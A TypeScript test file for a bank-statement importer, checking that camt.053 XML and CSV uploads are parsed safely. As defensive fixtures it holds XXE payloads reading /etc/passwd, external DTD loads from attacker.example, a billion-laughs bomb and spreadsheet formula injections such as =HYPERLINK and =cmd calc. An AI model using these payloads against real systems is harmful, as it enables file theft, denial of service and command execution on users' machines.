import { describe, expect, it } from "vitest";

import { madeUpIban } from "../sepa/made-up.ts";
import { readBankList } from "./read.ts";
import { csvCell, plain, reference } from "./text.ts";
import { readXml, XmlFault } from "./xml.ts";

const bytes = (text: string): Uint8Array => new TextEncoder().encode(text);
const fault = (input: string | Uint8Array): unknown => {
  const found = readBankList(typeof input === "string" ? bytes(input) : input);
  return found.ok ? "read" : found.fault;
};
const NS = 'xmlns="urn:iso:std:iso:20022:tech:xsd:camt.053.001.08"';
const camt = (inside: string): string => `<?xml version="1.0"?><Document ${NS}><BkToCstmrStmt><Stmt><Acct><Id><IBAN>${madeUpIban(9)}</IBAN></Id></Acct>${inside}</Stmt></BkToCstmrStmt></Document>`;
const entry = (text: string): string =>
  `<Ntry><Amt Ccy="EUR">1.00</Amt><CdtDbtInd>CRDT</CdtDbtInd><Sts><Cd>BOOK</Cd></Sts><BookgDt><Dt>2027-03-01</Dt></BookgDt><NtryDtls><TxDtls><RmtInf><Ustrd>${text}</Ustrd></RmtInf></TxDtls></NtryDtls></Ntry>`;
const textOf = (xml: string): string | undefined => {
  const found = readBankList(bytes(xml));
  return found.ok ? found.accounts[0]?.bookings[0]?.text : undefined;
};

describe("files that mean harm", () => {
  it("refuses entities of the file's own, inside and outside", () => {
    const attacks = [
      `<!DOCTYPE Document [<!ENTITY x SYSTEM "file:///etc/passwd">]>${camt(entry("&x;"))}`,
      `<!DOCTYPE Document SYSTEM "http://attacker.example/x.dtd">${camt("")}`,
      `<!DOCTYPE l [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;">]>${camt(entry("&b;"))}`,
      `<!DOCTYPE d [<!ENTITY % p SYSTEM "http://attacker.example/p"> %p;]>${camt("")}`,
      camt(entry("&x;")),
      camt(entry("a & b")),
      camt(entry("&#0;")),
      camt(entry("&#xD800;")),
      camt(entry("&__proto__;")),
    ];
    for (const attack of attacks) expect(fault(attack), attack.slice(0, 60)).toBe("broken");
    expect(textOf(camt(entry("M&#252;ller &amp; S&#xF6;hne &lt;b&gt; <![CDATA[<i>&x;</i>]]><!-- no -->")))).toBe("Müller & Söhne <b> <i>&x;</i>");
  });

  it("refuses XML that is broken, too deep or too wide", () => {
    const broken = ["<a>", "<a></b>", "<a/><b/>", "<a b=c/>", '<a b="1" b="2"/>', "<a><![CDATA[x", "<!-- x", "<a>x</a>y", "<1/>", "<a", "<", "<?xml", "</a>", "< a/>"];
    for (const text of broken) expect(() => readXml(text), text).toThrow(XmlFault);
    expect(() => readXml("<a>".repeat(100_000))).toThrow(XmlFault);
    expect(() => readXml(`<a ${Array.from({ length: 100_000 }, (_, i) => `xmlns:n${i}="x"`).join(" ")}/>`)).toThrow(XmlFault);
    expect(fault(camt("<x/>".repeat(700_000)))).toBe("broken");
  });

  it("takes only elements of the bank's own vocabulary", () => {
    expect(textOf(camt(entry("x").replace("<Ntry>", '<Ntry xmlns="urn:other">')))).toBeUndefined();
  });

  it("says what a wrong file is", () => {
    expect(fault("")).toBe("empty");
    expect(fault(" \r\n ")).toBe("empty");
    expect(fault(new Uint8Array([0x50, 0x4b, 3, 4, 0]))).toBe("zip");
    expect(fault("%PDF-1.7 ...")).toBe("pdf");
    expect(fault(new Uint8Array([0xd0, 0xcf, 0x11, 0xe0, 0, 0]))).toBe("not-text");
    expect(fault(new Uint8Array(10 * 1024 * 1024 + 1))).toBe("too-large");
    expect(fault('<?xml version="1.0" encoding="UTF-7"?><a/>')).toBe("not-text");
    expect(fault('a;"b')).toBe("columns");
    expect(fault('"a;b')).toBe("broken");
  });

  it("limits rows, columns and cells", () => {
    const head = "Buchungstag;Verwendungszweck;Betrag\n";
    expect(fault(head + "\n".repeat(60_000))).toBe("broken");
    expect(fault(head + `${";".repeat(200_000)}\n`)).not.toBe("read");
    expect(fault(head + `01.03.2027;${"x".repeat(5000)};1,00\n`)).toBe("broken");
  });

  it("takes the sting out of texts", () => {
    const list = readBankList(bytes('Buchungstag;Auftraggeber/Empfänger;Verwendungszweck;Betrag\n01.03.2027;"=HYPERLINK(""http://attacker.example"")";"\t=cmd|\' /C calc\'!A0";1,00\n01.03.2027;@SUM(A1);+-=1+1;2,00\n'));
    expect(list.ok && list.accounts[0]!.bookings.map((one) => [one.name, one.text])).toEqual([['HYPERLINK("http://attacker.example")', "cmd|' /C calc'!A0"], ["SUM(A1)", "1+1"]]);
    expect(plain("a\u202Eb\u0000c\u200B\n\n d")).toBe("ab c d");
    expect(plain("＝1+1")).toBe("1+1");
    expect(plain("🎾".repeat(200), 5)).toBe("🎾🎾");
    expect(["=1", " =1", "+1", "-1", "@a", "\ta", "ok", 'a"b', "＝1"].map(csvCell)).toEqual(['"\'=1"', '"\' =1"', '"\'+1"', '"\'-1"', '"\'@a"', '"\'\ta"', '"ok"', '"a""b"', '"\'＝1"']);
    expect([reference("+1+1"), reference("B1-1"), reference("NOTPROVIDED"), reference("<b>"), reference("x".repeat(36))]).toEqual([null, "B1-1", null, null, null]);
  });

  it("never throws and never hangs, whatever is cut or changed", () => {
    const good = [
      camt(entry("B-1042 EREF+B1-1") + '<Bal><Tp><CdOrPrtry><Cd>CLBD</Cd></CdOrPrtry></Tp><Amt Ccy="EUR">1</Amt><CdtDbtInd>CRDT</CdtDbtInd></Bal>'),
      `Buchungstag;Auftraggeber/Empfänger;Buchungstext;Verwendungszweck;Betrag;Währung\n01.03.2027;Test Person;RUECKLASTSCHRIFT;"EREF+B1-1 ""AC04""";-1.234,56;EUR\n`,
    ];
    let seed = 7;
    const next = (below: number): number => {
      seed = (seed * 1_103_515_245 + 12_345) % 2_147_483_648;
      return seed % below;
    };
    const started = Date.now();
    for (const text of good) {
      const source = bytes(text);
      for (let i = 0; i < source.length; i += 3) expect(() => readBankList(source.slice(0, i))).not.toThrow();
      for (let round = 0; round < 3000; round += 1) {
        const spoiled = source.slice();
        for (let i = 0; i <= next(6); i += 1) spoiled[next(spoiled.length)] = next(256);
        const found = readBankList(spoiled);
        if (found.ok)
          for (const account of found.accounts)
            for (const one of account.bookings) if (!Number.isSafeInteger(one.cents) || !/^\d{4}-\d\d-\d\d$/.test(one.day)) throw new Error(JSON.stringify(one));
      }
    }
    for (let round = 0; round < 500; round += 1) readBankList(Uint8Array.from({ length: 300 }, () => next(256)));
    expect(Date.now() - started).toBeLessThan(20_000);
  });

  it("reads a very long list in good time", () => {
    const rows = Array.from({ length: 40_000 }, (_, i) => `01.03.2027;Test Person ${i};B-${i} EREF+${"x".repeat(30)};1,00`).join("\n");
    const started = Date.now();
    expect(fault(`Buchungstag;Auftraggeber/Empfänger;Verwendungszweck;Betrag\n${rows}`)).toBe("read");
    expect(Date.now() - started).toBeLessThan(15_000);
  });
});
